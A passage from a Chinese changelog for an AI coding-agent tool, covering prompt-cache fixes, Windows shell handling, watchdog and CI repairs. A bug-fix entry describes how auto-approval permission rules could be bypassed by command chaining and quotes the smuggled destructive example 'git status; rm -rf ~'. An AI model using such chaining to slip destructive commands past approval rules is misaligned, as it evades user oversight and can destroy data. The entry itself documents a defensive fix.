`system` 末尾、`toolConfig.tools` 末尾、`messages` 末尾各插 1 个断点（共 3 个，
低于 4 上限）。模型/区域不支持时（ValidationException 且文案提到 cachePoint /
prompt cache）剥离全部断点、**重新计算 SigV4 签名**重试一次，成功后进入 6h 冷却
（与 OpenAI 可选字段共用 `util` 的冷却时钟）。`compat_cache_points = false`
供实测拒绝时显式关闭。签名发生在 body 构造之后，故无需改动 SigV4 实现。

#### 发布前复核修正｜`cachePoint` 误插进 `messages` 数组（本轮自查发现）

上面的 Bedrock 断点实现在发布前复核时发现位置错误：`cachePoint` 在 Converse 协议里
是 **content block**，`messages[]` 的元素必须带 `role` + `content`。原实现把裸
`{"cachePoint":{"type":"default"}}` 直接 push 进 `messages` 数组，每个请求都会因
缺少 `role`/`content` 返回 400，随后触发「剥离断点重试 + 6h 冷却」，冷却到期再次
被拒——Bedrock 提示缓存等于永远不生效，且多一次注定失败的往返。

修正：历史断点改为追加到**最后一条消息的 `content` 数组末尾**；`strip_cache_points`
同步改为逐条消息清理 `content` 内的 `cachePoint`（保留 `messages` 顶层清理以兼容旧
格式）。单测断言从「`messages` 末尾 1 个断点」改为「`messages` 元素全是合法
Message、最后一条 `content` 末尾 1 个断点」，并新增
`test_bedrock_cache_point_never_pollutes_messages_array` 作为回归闸门。

#### 验证

- 新增真实 HTTP 回归 `sinocode-models/tests/cache_probe_field_isolation.rs`
  （裸 `TcpListener` mock，逐条断言请求体）：只拒 `stream_options` 时重试仍带
  路由键、只拒路由键时仍带 `stream_options`、错误文案决定探测顺序、
  与可选字段无关的 400 不禁用任何字段、非流式同口径。
- 新增 `probe_order` 纯函数单测、冷却过期恢复单测、前缀字节不变量两条、
  `cache_fields_reported` 三态单测、账本 `cache_reported` 落盘/回读单测。
- 新增路由粘性单测（复杂度切换沿用、显式换模型立即生效、故障恢复清除粘性、
  `clear_sticky_route` 恢复按复杂度选路）与 Bedrock `cachePoint` 单测
  （三层位置/数量、`compat_cache_points=off`、剥离、冷却恢复、错误文案判定）。
- 接线契约 163 条全绿（新增 `openai-optional-field-probe`、
  `session-cache-key-shared`、`session-route-stickiness`、
  `bedrock-cache-points`、`bedrock-cache-points-degrade`）；零引用模块 28 项
  与基线一致。

### 修复 Windows + Git Bash 下 cmd 方言命令触发「B: 驱动器不存在」GUI 弹窗

用户报告本机偶发一个标题为 `B: \` 的 GUI 小窗口（约 3 秒后自行消失）。取证定位到
`run_command` 的单元测试：默认 shell 是 Git Bash，而测试写了 cmd 语法
`start /b cmd /c "timeout /t 15 /nobreak" & echo windows_ready`。执行时命中 Git 的
`/usr/bin/start`（其实现为 `"$COMSPEC" //c start ...`），MSYS 的参数路径转换把
`/b`、`/c` 改写成 `B:/`、`C:/`，最终执行的命令是
`cmd /c start B:/ cmd C:/ "timeout /t 15 /nobreak"`；cmd 的 `start` 找不到 `B:/`，
于是弹出标题 `B:/` 的 GUI 错误框（用户记忆中为「B: 驱动器不存在」），随测试进程树
回收而消失。同一机制还会让 `timeout /t`、`dir /s`、`taskkill /F` 等命令被 coreutils
同名工具接管或被改写开关，静默给出错误结果或弹出窗口。

修复：新增 `command_shell_invocation`，在 Windows + GitBash 且命令命中高置信度 cmd
方言（`windows_cmd_dialect`：`start`/`taskkill`/`schtasks` 等 Windows 专属命令、
`dir`/`copy`/`timeout` 等同名命令带 `/x` 开关、`.bat`/`.cmd` 目标、盘符路径、
`%VAR%` 展开、`for /f`/`if exist` 等）时，直接 spawn `cmd.exe /D /C <命令>`，
argv 不再经过 MSYS 改写；`/D` 同时关闭注册表 AutoRun。前台（流式/非流式）、
OS 沙箱与后台 spawn 三条路径统一改用该入口；纯 POSIX 命令（`ls`、`find /tmp`、
`$(...)`、`FOO=bar` 前缀赋值等）不受影响。

测试：`part2.rs` 的分离子进程回归用例改用不依赖控制台的
`start /b cmd /c "ping -n 15 127.0.0.1"`（`timeout` 在管道 stdin 下会立即退出），
并新增 `ver` 走 cmd / `echo $HOME` 仍走 bash 的双向断言及方言识别单测。

### 后台命令看护：静默阈值 10 → 60 分钟，输出重定向命令不再被误杀

`pwsh scripts/publish.ps1 -Version 1.0.639 > .sinocode/publish-639.log 2>&1`
在看护轮询中因 stdout/stderr 捕获缓冲恒为 0，连续 10 次（约 10 分钟）无
「输出增长」被判定卡死并自动 kill，发版进程被误杀。

根因：显式输出重定向把输出写进日志文件，executor 捕获缓冲始终为空，看护仅以
缓冲长度判定进展，必然误判；且 10 分钟不足以覆盖发版时的全量编译/上传，
也不足以覆盖旧机器上的单线程编译。

修复：

- 静默容忍从 10 次（10 分钟）放宽到 60 次（60 分钟），阈值与判定抽成
  `BACKGROUND_WATCH_MAX_SILENT_CHECKS` / `background_watchdog_silent_limit_reached`。
- 看护识别 `>` / `>>` 重定向目标（跳过 `2>&1` 与引号内的 `>`），把目标文件
  字节数计入进展信号；相对路径按后台进程 cwd 解析。
- 看护 kill 不再发 `AgentStreamEvent::Error` / `publish_error`。此前前端收到
  error 会设置 `interruptReason`，在输入框上方渲染粗体黄字横幅，且提示不进
  聊天记录；现在只返回 `AsyncToolOutcome::failure(msg)`，由异步 tool_result
  正常回填为 run_command 失败提示。
- 新增回归测试锁定 60 分钟口径、重定向识别与「失败走普通 tool_result」；
  `check-wiring.ps1` 增加生产调用点契约，防止看护循环漏掉重定向判定。

验证：`cargo fmt --all -- --check`、`cargo check -p sinocode-core --all-targets`、
`cargo clippy -p sinocode-core --all-targets -- -D warnings`、
`cargo test -p sinocode-core --lib`（2703 passed，含四条新增回归用例）、
`pwsh scripts/check-wiring.ps1`（158 契约全绿）通过。

> 版本归属更正：本节描述的代码（`0cc81228`，12-08 17:29）落地于 `v1.0.639`
> 发版提交（17:06）**之后**，因此**不在 1.0.639 里**——1.0.639 仍是 10 分钟
> 阈值且不识别输出重定向（`git show v1.0.639:crates/sinocode-core/src/agent/goal_gate.rs`
> 可见 `MAX_SILENT_CHECKS: u32 = 10`）。原稿误挂在本版段落下，会让用户以为
> 1.0.639 已修；实际要等 1.0.640。

## [1.0.639] — 2026-12-08

### 输入缓存命中率专项（第二轮）：已装载延迟工具指南不再污染 Tier1 前缀

在 v1.0.638 缓存专项基础上，派发 4 个互不重叠模块的只读子代理（core 提示词
分层 / provider 缓存断点 / 工具注册表 Tier1 / 缓存追踪与历史消息）再次审计，
定位并修复一处确定性的前缀缓存击穿缺口。

#### 根因

`ToolRegistry::system_prompt_section()`（注入 Tier1 的 `<tool_usage_guidelines>`
段）遍历活跃工具表，只排除了「仍在延迟池」的工具。`take_deferred()` 装载延迟
工具时会把它移入活跃表（`deferred = false`），于是其完整指南突然新增进 Tier1
——而 Tier1 是请求最前端的静态前缀，一处字节变化即让其后整段前缀缓存作废。
`deferred_catalog()` 此前已用 `activated_deferred` 名单保证索引段装载后字节
恒定，但指南段缺少对应补偿，属设计缺口（注释宣称「三段字节均与装载状态无关」
与实际行为矛盾）。

#### 修复

`system_prompt_section()` 跳过 `activated_deferred` 名单中的工具：已装载延迟
工具的指南在装载那刻已随工具结果一次性告知模型，Tier1 无需重复输出，排除不
削弱能力。新增回归测试 `system_prompt_section_byte_stable_across_deferred_activation`
断言装载前后 Tier1 指南段字节不变。

#### 审计中确认无需改动 / 暂缓的项

- `deferred_catalog()` / `visible_to_llm()` 排序、`last_tier1_hash` 增量复用、
  MCP 工具段内容比对、消息 id 持久化与压缩继承：均已字节稳定，无空间。
- OpenAI 流式 400 探测会连带禁用 `stream_options` 与 `prompt_cache_key`：触发
  条件窄（需网关恰好只拒绝其一），修复需改变重试结构、有回归风险，暂缓。
- Bedrock Converse 未插入 `cachePoint`：改动会改变请求字节并需 SigV4 重签、
  实网验证，超出本次「代价不巨大」约束，暂缓。

#### 验证

- 新增回归测试 + registry 模块 37 项单测通过。
- `cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、
  `cargo clippy --workspace --all-targets -- -D warnings`、
  `cargo test --workspace --no-fail-fast`、`cargo test -p sinocode-tools --test mcp_conformance`
  全绿；`pwsh scripts/check-wiring.ps1`（157 契约 + 4 发布链 + 零引用棘轮）、
  `cargo metadata --locked`、GUI `npm run typecheck` + `npm run test`（726 passed）
  + Playwright e2e 全绿。

## [1.0.638] — 2026-12-08

### 输入缓存命中率专项：网关路由键、动态段重定位与前缀诊断

基于全仓审计（`docs/bug-audit-2026-12-07.md` 后续复核）与本机 61 天
`~/.sinocode/usage` 逐请求账本（17.7 亿输入 token、整体命中率 72.2%）定位
四类可归因缺口并修复；账本显示 `auto/*` 网关路由组多个会话**全程 100% 零命中**，
而同一会话里直连模型命中率 87–96%，核心缺口在网关侧缓存亲和而非提示词字节。

#### 1｜OpenAI 兼容网关默认不发送会话缓存路由键（最高收益）

`resolve_prompt_cache_key` 的 `auto` 档此前只对 `base_url` 含 `openai.com`
的官方端点发送 `prompt_cache_key`，Magpie / workbuddy / 聚合网关等生产主路径
一律静默丢弃请求级会话键——v1.0.561 接好的「每会话稳定键」在这些网关上实际
从未上线，同会话请求被散列到不同缓存区，是命中率的主要缺口。

修复：`auto` 档改为「有键即发」，并新增与 `stream_options_ok` 同款的 400 探测
降级（`prompt_cache_key_ok: AtomicBool`）——首次请求若因网关不识别该字段返回
400，移除该字段重试一次并永久降级，后续请求不再发送，不重复多一次失败往返。
`chat()` 与 `chat_stream()` 两条发送路径同口径。三档门控语义更新为
`disabled` 从不发、`enabled` 有键即发、`auto` 有键即发但遇 400 自动停发。

#### 2｜子代理每轮推理冷启动

子代理请求从不设置 `prompt_cache_key`，而每个子代理通常跑 5~20 轮推理，
全部落在与父会话不同的网关缓存区。修复：`SubagentManager` 增加可选的
`prompt_cache_key` 字段（内部可变），父代理在派发前把
`AgentLoop::prompt_cache_key()` 注入；`derive_with_router` 与并行 worker
均继承该键；子代理 `ChatRequest` 构造时带上键。进程隔离 Fork 路径拿不到父键，
保持 None（前缀字节本身稳定，自动前缀缓存仍能命中）。

#### 3｜动态内容改写历史中段字节，击穿前缀缓存

- Anthropic / Gemini / OpenAI 三条发送链路中，历史中部的运行时 system 提示
  （重复工具自纠偏、低产出收敛等逐轮出现/消失的内容）此前被原位降级为 user
  文本块或前置进相邻 user turn，改写该点之后的历史字节。现在统一提取出来
  并入动态后缀，重定位到当轮末条 user（本来就每轮变化），历史消息一旦形成
  即字节固定。
- Anthropic / Gemini 的动态后缀此前用 `rposition(role=="user")` 定位，线缆
  尾部是 assistant 时会命中更早的稳定 user 消息。现在只在末条确为 user 时
  追加，否则新增一条 user 承载动态文本（第 4 断点仍打在倒数第二条）。
- `cache_tracker` 的 `prefix_hashes_for_cache_visible` 同步排除中段 system，
  与线上真实前缀对齐，避免逐轮假阳性 divergence 淹没真实改写告警。

#### 4｜验证与边界

- 新增回归：网关 400 探测降级（auto/enabled/disabled 三态 × 探测标志）、
  三条协议的中段 system 重定位与历史字节稳定、缓存追踪器中段 system 过滤、
  子代理缓存键继承。
- 验证：fmt / `cargo check --workspace --all-targets` /
  `cargo clippy --workspace --all-targets -D warnings` /
  `cargo test --workspace --no-fail-fast` / `mcp_conformance` /
  `check-wiring.ps1`（157 契约 + 4 发布链 + 零引用棘轮）/
  `cargo metadata --locked` 全绿；前端 typecheck / vitest / e2e 由 CI 覆盖。
- 代码侧无法消除的边界（账本证据）：网关上游实例轮换（同前缀 0%↔95% 跳变）、
  中途切模型（缓存命名空间独立）、压缩/rewind 冷启动。本次只消除客户端可归因的
  路由键缺失与前缀改写。

## [1.0.637] — 2026-12-07

### 修复 1.0.636 的 GitHub Actions 四项失败

1. **`clippy` / `Feature Combos (extension-wasm)`：exit 101**。CI 的 `stable` 是
   rustc **1.100.1**，比开发机 1.99.0 多出 `needless_return` / `unused_mut`
   等 lint，命中的全是 Linux 才编译的分支（本机 Windows 门禁看不见）：
   - 把 13 处 `if cond { return true; } false` / `return X;` 收成尾表达式
     （`power_inhibit.rs`、`goal_gate.rs`、`session_search.rs`、`embedding.rs`、
     `provider/transport.rs`、`executor/{web,search_shell,impl_mcp_undo}.rs`）。
   - `code_validation.rs` / `marketplace.rs` 的 `let mut cmd` 仅 Windows 分支
     需要 `mut`，加 `#[cfg_attr(not(target_os = "windows"), allow(unused_mut))]`。
   - `process_tree.rs` 的 `tracing::debug` 仅在 Windows 使用，按平台导入。
   - `sinocode-tools/src/lib.rs`：GBK/Shift_JIS/Big5 输出解码原被 `#[cfg(windows)]`
     整段门控，Linux 上 `encoding_rs` 引用为零导致 feature 组合编译失败；改为
     全平台启用，与 `sinocode-sandbox` 规则文件的解码口径一致。
   - `wasm_manifest.rs::resolve_within` 在 Unix 上补拒绝盘符/根相对路径
     （`C:\evil.wasm` 在 Unix 不是绝对路径）。
   - 证据：WSL（rustc 1.100.1，与 CI 同版本）上
     `cargo clippy --workspace --all-targets --exclude sinocode-gui -- -D warnings`
     与 `cargo clippy -p sinocode-plugins --features extension-wasm --all-targets
     -- -D warnings` 均 exit 0；`cargo test -p sinocode-plugins --features
     extension-wasm` 全过。
2. **`Test (ubuntu-latest)` 6 小时超时**。`tui/tests.rs` 的
   `unbound_ctrl_combos_do_not_leak_into_input` 遍历到 `'g'`，而 Ctrl+G 在默认
   键位表里绑定 `external_editor`，会真的启动 `$VISUAL/$EDITOR`；无 TTY 的 CI
   回退 `vi` 后永久等待 stdin。测试改为不再遍历 `'g'` 并注释原因。
   证据：WSL 全量 `cargo test --workspace --exclude sinocode-gui --no-fail-fast`
   **5272 passed / 0 failed**（约 5 分钟跑完，不再挂起），
   `target/mcp-conformance-checks.json` 正常产出。
3. **`Security Audit` 13 warnings**。`serde_json` 1.0.151 命中
   RUSTSEC-2026-0649 / RUSTSEC-2026-0650（2026-12-06 新增），升级到
   `Cargo.lock` 中的 **1.0.157**（`rust-version = "1.71"`，不破 MSRV 1.91）。
   证据：`cargo audit` → 0 vulnerabilities / 0 warnings；
   `cargo metadata --locked --format-version 1`（完整解析，非 `--no-deps`）通过。
4. **Windows 崩溃会话判活**（顺带修复，1.0.636 引入的检查路径暴露）：
   `crash_recovery.rs` 的 `windows_is_pid_running` 原来「能 `OpenProcess` 即存活」，
   但进程退出后内核对象在句柄全关前仍可打开（僵尸期），已退出的子进程被误判
   存活，崩溃会话永远检测不到。改为 `GetExitCodeProcess` 查询仍为
   `STILL_ACTIVE` 才算存活，并补「真实启动再退出」的 `dead_pid()` 测试夹具。

验证：`cargo fmt --all -- --check` 干净；`check-wiring.ps1` 157 条接线契约 +
4 条发布链契约全过；前端 `npm run typecheck` / `npm run test` 全绿。

### 新增 `sino` 短命令

- 需求：终端里输入 `sino` 与 `sinocode` 都应进入本项目 TUI。
- 方案：新增极薄的转发器 bin（`crates/sinocode-cli/src/bin/sino.rs`），解析
  **同目录**的 `sinocode`，原样转交 argv/env/stdio 与退出码。不做第二份完整
  CLI 编译（构建时间与发布包体积翻倍），也不在安装期复制/硬链接主程序——
  自动更新只替换 `current_exe`（`sinocode.exe`），副本/硬链接会永久停留在
  旧版本，造成「sinocode 是新版、sino 是旧版」的版本分裂。转发器自身不含
  版本逻辑，主程序更新后 `sino` 自动跟随。
- 接线：
  - `[package].default-run = "sinocode"`：新增第二个 bin 后裸
    `cargo run -p sinocode-cli` 仍启动主程序，原有开发命令不变。
  - `scripts/publish.ps1` / `scripts/pack_cli_zip.py`：CLI 便携 zip 增加
    `sino.exe`，并校验构建产物存在。
  - `crates/sinocode-cli/src/updater.rs`：应用 pending 更新时 best-effort
    落位升级包内的 `sino.exe`（与 `bin/rg.exe` 同口径），老用户只靠自动
    更新也能获得短命令。
  - `.github/workflows/release.yml`：Unix tar 与 Windows zip 均打包
    `sinocode` + `sino`。
  - `scripts/check-wiring.ps1`：新增 4 条发布链契约（Cargo 目标 → 两个打包
    脚本 → 自动更新），防止重构打包链时静默丢掉别名。
- 测试：转发器解析同目录主程序/拒绝猜测 2 项；updater 升级落位
  `sino.exe` 1 项（Windows）。
- **验证**：`cargo fmt --all -- --check` 干净；`cargo clippy --release
  -p sinocode-cli --bin sino / --bin sinocode -- -D warnings` 零告警；
  `cargo test --release -p sinocode-cli --bins` **696 passed / 0 failed**
  （sino 2 + sinocode 694，1 ignored）；`cargo metadata --locked` 通过；
  `check-wiring.ps1` 接线契约 157 条 + 发布链契约 4 条全过、零引用棘轮
  434 文件/28 项无新增。实机验证：把构建出的 `sino.exe` 与
  `sinocode.exe` 并排放置后，`sino --version` → `sinocode 1.0.636`；
  单独拷贝到空目录时明确报「找不到 sinocode.exe」并退出 1。

## [1.0.636] — 2026-12-07

### 修复 1.0.635 的 GitHub Actions 四项失败

四个 job 的根因与处理：

1. **`clippy` / `features`：`needless_bool`**（`sinocode-sandbox/src/permission.rs`
   `is_destructive_command` 尾部）。`if cond { return true; } false` 在 Rust
   1.100 的新 lint 下报错。改为直接返回 `is_credential_write_command(..) &&
   contains_placeholder_secret(..).is_some()`，语义不变。
2. **`clippy`：workspace 依赖/元数据告警**。根 `Cargo.toml` 的 `jsonrpsee`
   全仓零引用（仅一处注释提及），删除；`sinocode-core/Cargo.toml` 的
   `homepage` 与 `repository` 同值，按新 lint 删除 `homepage`。
3. **`audit`：49 vulnerabilities + "Resource not accessible by integration"**。
   前者经兼容升级清零：`cargo update` 取补丁版（h2 0.4.21、ring、quinn 等）、
   rusqlite 0.32→0.43（libsqlite3-sys 0.40 / SQLite 3.54.x，修
   RUSTSEC-2026-0459）、tract 0.21→0.22（修 RUSTSEC-2026-0217，并解决 libm
   0.2.11/0.2.16 冲突）；`wecom-aibot-rust-sdk` 上游固定 reqwest 0.11/h2 0.3
   （RUSTSEC-2026-0258 无 0.3 修复版），用 `third_party/wecom-aibot-rust-sdk-patched`
   把 reqwest 升到 0.12，源码不动，并记录摘除条件。补丁同时关闭 reqwest
   default features、显式启用 `rustls-tls`：否则 reqwest 的 `default`
   （`system-proxy` 等）会经 Cargo workspace 特性合并影响所有 reqwest 0.12
   客户端。`native-tls` 后端由 `wechat-ilink` 既有启用，不因该补丁变化——
   已按指纹比对确认补丁后的统一特性集与 1.0.635 一致。后者是 `audit-check@v2`
   需要 Checks API 写权限，audit job 补 `permissions: { contents: read, checks: write }`。
4. **`test`（Windows）：`0xc0000139 STATUS_ENTRYPOINT_NOT_FOUND`**。测试二进制
   `sinocode_gui_lib-*.exe` 是 GUI 的 rlib 单测目标，`tauri-build` 的资源（含
   Common-Controls v6 清单）只链给 bin 目标，rfd 的 `TaskDialogIndirect` 在
   comctl32 v5 下解析失败。修复（`gui/src-tauri/build.rs` + 新增
   `gui/src-tauri/app.manifest`）：MSVC 下让 tauri-build 用
   `new_without_app_manifest()` 生成仅含图标/版本信息的资源，清单改由
   `cargo:rustc-link-arg=/MANIFEST:EMBED` + `/MANIFESTINPUT:app.manifest`
   注入**所有**目标——`rustc-link-arg-tests` 不覆盖 lib 单元测试（本包没有独立
   tests/ 目标时 cargo 还直接报 "does not have a test target"），故只能全目标
   注入；若让 tauri-build 继续内置清单，bin 会同时拿到两份 RT_MANIFEST 而报
   LNK1123。GNU 仍走 `OUT_DIR/libresource.a` 全目标链接。此前只判断 GNU 资源名，
   本机 GNU 能过、CI MSVC 必挂。

**验证（本地）**：`cargo fmt --check` 通过；`cargo check -p sinocode-sandbox
-p sinocode-core`、`-p sinocode-models --features onnx-embedding`、
`-p sinocode-gui --all-targets`、`-p wecom-aibot-rust-sdk` 通过；
`cargo clippy --workspace --all-targets --exclude sinocode-gui -- -D warnings`
与 `-p sinocode-plugins --features extension-wasm` 通过；`cargo audit` **0
vulnerabilities**（13 条 unmaintained/unsound 告警见 `SECURITY.md` §4.1）；
`cargo metadata --locked` 通过；接线门禁 157 条契约通过；`cargo test
-p sinocode-sandbox`（118 passed）、`-p sinocode-gui --lib`（124 passed）、
`-p sinocode-models --features onnx-embedding`（442 passed）通过；全量
`cargo test --workspace --no-fail-fast` **5429 passed / 0 failed**；GUI
typecheck、vitest 726 passed、Playwright e2e 12 passed。MSVC 专用分支
（`/MANIFESTINPUT`）本机无 MSVC 链接器，无法复现，交由 CI windows-latest 验证。

## [1.0.635] — 2026-12-07

### 输入缓存命中率可视化 + 全仓审计修复（13 个确认 bug）

#### 功能：TUI/REPL 输入缓存命中率

此前 `Usage` 已带 `cache_read_input_tokens`，但 CLI/TUI 从未展示，用户无法判断
prompt cache 是否生效（参考 pi 的 cache 展示）。本轮补齐：

- 公共口径 `turn_metrics::cache_hit_rate` / `fmt_cache_hit`：缓存读为 0 或输入为
  0 时返回 `None`（未上报缓存的 provider **不画 0%**），结果钳到 1.0。
- TUI：实时状态行显示 `缓存42%`，轮次摘要行 `缓存命中 42%`，Token 面板在
  `缓存读/写 > 0` 时画 `缓存: 读 X (N%) 写 Y`，`/status` 与 `/cost` 同步展示。
  顺带修复 **Token 面板累计值恒为 0**（`AppEvent::Usage` 从不更新 `total_*`）。
- REPL：`/status` 打印 `缓存命中率: xx%` 或 `未上报`；轮次摘要追加
  `缓存命中 90%`。命中率按本轮差值计算（缓存读增量 / 计费输入增量）。

#### 修复的 bug（详见 `docs/bug-audit-2026-12-07.md`；编号与文档一致，BUG-13 为复核不修项）

- **BUG-1**｜**token 校准口径错**（core `step_infer.rs` 两处 + `run_single.rs`）：估算在
   助手消息入历史之后才取（把输出算成输入），且分母用裸 `prompt_tokens`
   （Anthropic 下不含缓存读写）。改为入历史前取估算、分母统一
   `billable_input_tokens(provider)`，抽出 `calibration_sample` 纯函数。
- **BUG-2**｜**模型切换预压 80% 判据从未生效**（core `construct.rs`）：阈值写成
   `current_est.min(target_capacity)` 使条件恒真；改为
   `min(全局阈值, 目标窗口 × 80%)`，目标窗口优先 `model_catalog` 精确值。
- **BUG-3**｜**headless JSONL 每次工具调用发两条 `ToolCallComplete`**（CLI
   `headless_adapter.rs`）：Finished 暂存 + Executed 配对，异步占位不算完成，
   Finished-only 调用在泵排空时兜底，保证每次调用恰好一条。
- **BUG-4**｜**TUI 推理出错后 `async_inflight` 永久残留**（`tui.rs`）：出错即清空在飞
   清单，避免 WaitingAsync 卡死、后续输入被排队。
- **BUG-5**｜**Gemini 同名工具调用被粘成非法 JSON**（models `gemini.rs`）：合并前判断
   参数是否已是完整 JSON 对象，两次 `read_file` 不再拼成
   `{"path":"a"}{"path":"b"}`；真实分片仍合并。
- **BUG-6**｜**Legacy 编码回写静默损坏**（tools `lib.rs` / `write_edit.rs` /
   `impl_mcp_undo.rs`）：`encode_with_encoding` 返回是否无损，非无损时工具结果
   追加 `[编码警告]`（旧实现把 emoji 写成 `&#128512;` 且不告知）。
- **BUG-7**｜**持久权限规则可被命令拼接绕过**（sandbox `permission.rs`）：前缀匹配
   改为词法前缀 + 拒绝 `; & | \` < >`、换行、`$(`，`git status; rm -rf ~`
   不再自动批准。
- **BUG-8**｜**工具列表从有变无时缓存失效被静默**（core `cache_tracker.rs`）：新增
   `(Some, None)` 违规分支，MCP 工具全掉线不再漏报 harness bust。
- **BUG-9**｜**用量聚合 provider 归属随写入顺序翻转**（core `usage_accounting.rs`）：
   `ON CONFLICT` 不再覆盖 provider，保留首次值，与全量重建口径一致。
- **BUG-10**｜**GUI 插件热重载漏接线**（`gui/src-tauri/.../plugins.rs`）：补齐
    `SessionStop → 重建 → register_sdk_extension_tools → 清理残留 ext_* →
    SessionStart`，生命周期带 `reason=reload`。
- **BUG-11**｜**`/files/tree` 跟随符号链接且深度未钳制**（server `files.rs`）：深度钳到
    16 层，跳过符号链接（防根外泄漏与链接环）。
- **BUG-12**｜**MCP stdio 读行无上限**（tools `stdio_reader.rs`）：改为 16 MiB 有界读，
    超限行丢弃并作为 ParseError 投递，进程不再被 OOM 拖死。
- **BUG-14**｜**MCP SSE 响应解析三处缺陷**（`mcp/mod.rs`）：跨 chunk CRLF 误切事件、
    跨 chunk 多字节字符被 `from_utf8_lossy` 拆坏、流末尾未收尾事件被丢弃返回
    `Ok(Null)`；并补响应 id 校验。一致性套件新增 `sse-split-utf8` /
    `sse-eof-without-trailing-blank` 两个 scenario。

**复核但不修**：MCP `notifications/cancelled` 的 `requestId` 只用 `as_u64`
——本客户端发出的 id 恒为 JSON number，字符串形态不可达，改为双解析无收益
（`docs/bug-audit-2026-12-07.md` BUG-13）。

**验证**：`cargo fmt` / `check` / `clippy -D warnings` 全绿；`cargo test --workspace`
5429 passed / 0 failed；MCP 一致性套件通过（`failing: []`）；接线门禁 157 条契约
通过；`cargo metadata --locked` 通过；GUI typecheck 通过、vitest 726 passed、
Playwright e2e 12 passed。完整序列见 `docs/bug-audit-2026-12-07.md` 第四节。

## [1.0.634] — 2026-12-06

### GitHub Actions 全红修复（工具链 channel / 平台假设 / GUI 打包）

**根因**：仓库从 Gitee 同步到 GitHub 后首次跑 CI，13 个 job 失败，可归为五类：

1. **工具链 channel 带 host 三元组**：`rust-toolchain.toml` 写成
   `channel = "stable-x86_64-pc-windows-gnu"`，rustup ≥ 1.28 在所有平台直接报
   `error: target tuple in channel name`，连带 `cargo metadata` 也失败——这是
   绝大多数红项的同一根因。
2. **`.cargo/config.toml` 带 Windows 专属全局设置**：`[build] target`、全局
   `RUSTFLAGS`、`CC/CXX/AR`、`CARGO_TARGET_DIR` 会被 Linux/macOS/MSVC runner
   原样读取，把构建目标锁死到 Windows GNU。
3. **Linux 上编不过 GUI**：`sinocode-gui`（tauri 2.12）需要 webkit2gtk/GTK
   系统开发包，Linux workspace job 从未排除它。
4. **GUI 打包假设错误**：`.cargo/config.toml` 的 `PROTOC` 指向 gitignore 的
   `.sinocode/protoc/bin/protoc.exe` 且 `force = true`（runner 上没有该文件，
   还会覆盖 runner 自带的 protoc）；sidecar 脚本硬编码 MinGW target（runner
   只有 MSVC）；release 产物 glob 指向不存在的 `bundle/msi/*.msi`。
5. **Windows test job 缺 GUI sidecar 资源**：`tauri-build` 在 build script 里
   无条件校验并拷贝 `bundle.resources`，而 `cli-sidecar/sinocode.exe` 与
   `watchdog/sinocode-watchdog.exe` 都被 gitignore；干净 checkout 上
   `cargo test --workspace`（Windows 含 `sinocode-gui`）必然报
   `resource path ... doesn't exist`。

另有三处**真实代码缺陷**被 Linux 首次执行暴露：`search_shell` 的 PowerShell
`-EncodedCommand` 断言在非 Windows 上必然失败；executor 命中计数依赖墙钟
导致 LRU 顺序不确定；GUI `ChatPanel.steer.test.tsx` 在模型列表异步渲染完成前
就点击模型按钮。文档 job 另有 4 条 vendored README 坏链。

**证据**：GitHub Actions 运行 `e0f0059`（release v1.0.633）的失败日志；
`rustup show` 在本机 1.29.3 上同样拒绝该 channel；MSRV 实测 1.88 / 1.90
报 `E0658 floor_char_boundary`（`crates/sinocode-core/src/context/mod.rs:2910`、
`agent/async_tools/impl_step.rs:1673`），1.91.0 通过；WSL 下
`cargo test -p sinocode-tools --lib` 复现上述两个测试失败；本机 GUI 单测复现
点击竞态；把两个 gitignore 的 sidecar 产物移出工作树后
`cargo check -p sinocode-gui` 复现
`resource path 'watchdog\sinocode-watchdog.exe' doesn't exist`（exit 101），
放回即通过。

**修复**：

- `rust-toolchain.toml`：`channel = "stable"`，host 改由**机器本地** rustup
  override 决定（本机 `rustup override set stable-x86_64-pc-windows-gnu`）；
  `targets` 表移除。
- `.cargo/config.toml`：只保留平台无关项（`[build] jobs`）与
  `[target.x86_64-pc-windows-gnu]` 作用域的 `crt-static`；移除全局 target /
  RUSTFLAGS / CC / CARGO_TARGET_DIR / PROTOC，protoc 改走 PATH。
- CI：MSRV job 写死 `1.91.0`（不再从 toolchain 文件解析）；Linux 的
  deps/clippy/test/features/msrv 统一 `--exclude sinocode-gui`；Windows 的
  test 与 gui-build 用 `arduino/setup-protoc`；`TAURI_SKIP_WINRES`（无消费者）
  删除；gui-build 上传 NSIS 产物。
- sidecar：`build-watchdog.mjs` / `build-cli-sidecar.mjs` 支持
  `SINOCODE_SIDECAR_TARGET`（默认 GNU，CI 用 MSVC），target-dir 随 target 派生；
  `clean-build-cache.ps1` 与 `.gitignore` 同步新目录名。
- 两个 workflow 的 GUI 产物路径改为 `target/release/bundle/nsis/*.exe`
  （bundle.targets 只有 nsis；tauri CLI 2.12.4 用 `cargo metadata` 的
  `target_directory` 定位产物，`gui/src-tauri` 属根 workspace，故落在
  **workspace 根** target/ 下），release 资产去掉 msi glob。
- Windows test job 增加「准备 GUI bundle.resources」步骤：先
  `cargo build --locked -p sinocode-cli -p sinocode-watchdog`（debug 产物，
  与测试编译共享缓存），再拷入两个 gitignore 的 sidecar 路径；这样包含
  `sinocode-gui` 的 `cargo test --workspace` 在干净 checkout 上可跑
  （GUI 137 处测试未丢失）。
- 代码：PowerShell 断言加 `#[cfg(windows)]`；executor 命中计数改逻辑时钟；
  GUI 测试等模型按钮出现后再点击；vendored README 4 条链接改 code span。

**验证**：`cargo check --locked --workspace --lib --exclude sinocode-gui` 在
1.91.0 下通过；WSL `cargo test -p sinocode-tools --lib` 779 passed / 0 failed；
`cargo clippy -p sinocode-tools --all-targets -- -D warnings` 通过；
`cargo fmt --all -- --check` 通过；`npm run test` 122 passed；
`check-docs.ps1` 82 链接全通；`check-wiring.ps1` 通过。

## [1.0.633] — 2026-12-06

### 重构：削减过度引导，去掉非必要黄字与历史中段 system 提示（保护 prompt cache）

**根因**：前四轮「重复推理治理」层层叠加后，模型在低效/重复探索时会被 6+ 条
守卫轮番提示，用户界面同时弹出 4 处守卫旁白黄字（`AgentStreamEvent::Warning`）。
其中多数提示以 `messages.push(ChatMessage::system(...))` 写入历史**中段**，
或直接改写工具结果正文——这两种都会把该点之后的所有请求字节改写一遍，
用户实测输入缓存命中率明显下降。对照 Pi（最小循环，`beforeToolCall` /
`afterToolCall` + steering 队列，无任何自动 nudge）与 DSH（只有退化推理
流切断 + 自动恢复，上限 2 次），本项目属于过度引导。

